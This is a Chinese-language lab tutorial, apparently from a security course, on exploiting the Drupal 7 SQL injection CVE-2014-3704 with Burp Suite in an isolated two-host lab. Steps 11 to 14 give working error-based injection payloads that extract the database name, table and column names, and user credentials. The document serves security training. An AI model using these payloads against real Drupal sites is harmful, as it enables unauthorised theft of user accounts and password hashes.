---
title: "Drupal CMS 漏洞"
date: 2026-01-07T09:00:00+08:00
categories: ["网络攻防"]
tags: ["网络攻防", "Drupal"]
description: "利用Drupal7.0到7.31版本出现的CVE-2014-3704 SQL注入漏洞，查询出用户信息。"
---

## 【实验目的】

利用Drupal7.0到7.31版本出现的CVE-2014-3704 SQL注入漏洞，查询出用户信息。

## 【知识点】

Drupal和Burp Suite。

## 【实验原理】

本实验使用Phpstudy搭建Drupal，利用Burp Suite抓取数据包，并将构造好的POC语句通过注入点注入，获取用户信息。

> Drupal：是使用PHP语言编写的开源内容管理框架（CMF），它由内容管理系统（CMS）和PHP开发框架共同构成，能支持从个人博客到大型社区驱动的网站等各种不同应用的网站项目。

> Burp Suite：是用于攻击web应用程序的集成平台，包含了许多工具。Burp Suite为这些工具设计了许多接口，以加快攻击应用程序的过程。所有工具都共享一个请求，并能处理对应的HTTP消息、认证、代理、日志、警报等。

## 【实验设备】

- 主机终端： Windows2008主机* 2台

## 【软件工具】

Drupal、Burp Suite

## 【实验拓扑】

实验拓扑如下图所示。

![Drupal CMS 漏洞：【实验拓扑】 配图 1](/images/security/sec-792573ef50fe.webp)

## 【实验思路】

Drupal CMS SQL注入爆数据。

## 【实验步骤】

### 1. Drupal CMS SQL注入爆数据

#### （1） 登录拓扑图右侧的目标主机，账号/密码：administrator/com.1234，双击桌面左侧phpStudy图标，单击【启动】按钮，开启phpstudy服务，如图所示。

![Drupal CMS 漏洞：（1） 登录拓扑图右侧的目标主机，账号/密码：administrator/com.1234…](/images/security/sec-e57244b08ab0.webp)

#### （2） 登录拓扑图左侧的攻击端主机，账号/密码：administrator/com.1234。打开火狐浏览器，在地址栏中输入http://192.168.1.10/Drupal，访问目标主机搭建的网站，如图所示。可看见一个用户登录的界面，Drupal7.0至7.3版本中database abstraction API的 expandArguments函数没有正确构造预准备的语句，这使远程攻击者有可乘之机。

![Drupal CMS 漏洞：（2） 登录拓扑图左侧的攻击端主机，账号/密码：administrator/com.123…](/images/security/sec-f0844d582c8f.webp)

#### （3） 设置浏览器代理。单击浏览器右上角【打开菜单】按钮，选中下拉菜单的【选项】按钮，进入设置，如图所示。

![Drupal CMS 漏洞：（3） 设置浏览器代理。单击浏览器右上角【打开菜单】按钮，选中下拉菜单的【选项】按钮，进入…](/images/security/sec-a48c18273a66.webp)

#### （4） 页面最底下有【网络设置】选项，点击【设置…(E)】按钮进入连接设置，如图所示。

![Drupal CMS 漏洞：（4） 页面最底下有【网络设置】选项，点击【设置…(E)】按钮进入连接设置，如图所示。 配图 5](/images/security/sec-214557d016d5.webp)

#### （5） 在连接设置页面，选中手动代理配置前的单选按钮，再将配置设置为如图所示，注：【不使用代理：(N)】文本框内容为空，设置完毕后单击【确定】按钮。

![Drupal CMS 漏洞：（5） 在连接设置页面，选中手动代理配置前的单选按钮，再将配置设置为如图所示，注：【不使用…](/images/security/sec-380b0b3455bb.webp)

#### （6） 启动攻击端主机桌面上的Burp Suite工具。双击桌面左侧Burpsuite文件夹，再双击burpsuite_community.jar程序，打开Burp Suite工具，如图所示。单击对话框中的Leave按钮，再单击对话框中的Next按钮，如图所示，最后单击Start Burp按钮，如图所示。

![Drupal CMS 漏洞：（6） 启动攻击端主机桌面上的Burp Suite工具。双击桌面左侧Burpsuite文件…](/images/security/sec-0190caf85b74.webp)
![Drupal CMS 漏洞：（6） 启动攻击端主机桌面上的Burp Suite工具。双击桌面左侧Burpsuite文件…](/images/security/sec-3e80cedc3d2c.webp)
![Drupal CMS 漏洞：（6） 启动攻击端主机桌面上的Burp Suite工具。双击桌面左侧Burpsuite文件…](/images/security/sec-b0a6164e8bbd.webp)

#### （7） 设置Burp Suite。选择Proxy→Options选项，将代理IP与端口设置的与浏览器中一致并将其勾选上即可，如图所示。

![Drupal CMS 漏洞：（7） 设置Burp Suite。选择Proxy→Options选项，将代理IP与端口设置…](/images/security/sec-643a805ea3e5.webp)

#### （8） 设置完成后，选择Proxy→Intercept→Intercept is off，开启监听。当状态变为Intercept is on说明已开启监听，如图所示。

![Drupal CMS 漏洞：（8） 设置完成后，选择Proxy→Intercept→Intercept is off…](/images/security/sec-88465eb03628.webp)

#### （9） 截获数据包。回到浏览器界面，在Username与Password文本框中分别输入admin和123（可以随便输，但需要自己记住），输入完成后单击Log in按钮，Burp Suite就能截取到POST数据包，如图所示。

![Drupal CMS 漏洞：（9） 截获数据包。回到浏览器界面，在Username与Password文本框中分别输入a…](/images/security/sec-0331050c7b1c.webp)

#### （10） 单击鼠标右键，选择Send to Repeater，将数据发送给Repeater模块，再单击上方Repeater按钮，进入Repeater模块，如图所示。

![Drupal CMS 漏洞：（10） 单击鼠标右键，选择Send to Repeater，将数据发送给Repeater…](/images/security/sec-ed0b7a1aefe6.webp)
![Drupal CMS 漏洞：（10） 单击鼠标右键，选择Send to Repeater，将数据发送给Repeater…](/images/security/sec-171f338fddd4.webp)

#### （11） 使用构造的POC。将pass字段后面的内容替换为以下内容，替换完毕后单击左上方Go按钮，可发现右侧回显结果后半部分爆出数据库Drupal，如图所示。

```
lol&form_build_id=&form_id=user_login_block&op=Log+in&name[0 or updatexml(0,concat(0xa,(database())),0)%23]=bob&name[0]=a
```

![Drupal CMS 漏洞：（11） 使用构造的POC。将pass字段后面的内容替换为以下内容，替换完毕后单击左上方G…](/images/security/sec-180d10a86485.webp)

#### （12） 爆表。将pass字段后面的内容替换为以下内容，查询出Drupal库下所有的表名。替换完成后，单击Go按钮，发现Drupal库下只有一个表users，如图所示。

```
lol&form_build_id=&form_id=user_login_block&op=Log+in&name[0 or updatexml(0,concat(0xa,(SELECT table_name FROM information_schema.tables WHERE table_schema like database() limit 70,1)),0)%23]=bob&name[0]=a
```

![Drupal CMS 漏洞：（12） 爆表。将pass字段后面的内容替换为以下内容，查询出Drupal库下所有的表名…](/images/security/sec-8eac447b26ad.webp)

#### （13） 爆字段。将pass字段后面的内容替换为以下内容，查询出usres表中所有字段的名字。替换完成后，单击Go按钮，发现usres表中的字段分别为uid、name、pass、mail、theme、signat，如图所示。

```
lol&form_build_id=&form_id=user_login_block&op=Log+in&name[0 or updatexml(0,concat(0xa,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_schema like database() and table_name like 'users' )),0)%23]=bob&name[0]=a
```

![Drupal CMS 漏洞：（13） 爆字段。将pass字段后面的内容替换为以下内容，查询出usres表中所有字段的名…](/images/security/sec-b2fd55543b45.webp)

#### （14） 爆数据。根据上一步骤查询出的字段，选择用处比较大的字段（name、pass）进行查看，将pass字段后面的内容替换为以下内容，查询出usres表中所有字段的名字。替换完成后，单击Go按钮，爆出用户名与密码，如图所示。

```
lol&form_build_id=&form_id=user_login_block&op=Log+in&name[0 or updatexml(0,concat(0xa,substring((SELECT group_concat(name,'',pass) FROM users),1,60)),0)%23]=bob&name[0]=a
```

![Drupal CMS 漏洞：（14） 爆数据。根据上一步骤查询出的字段，选择用处比较大的字段（name、pass）进行…](/images/security/sec-c80b565e0830.webp)
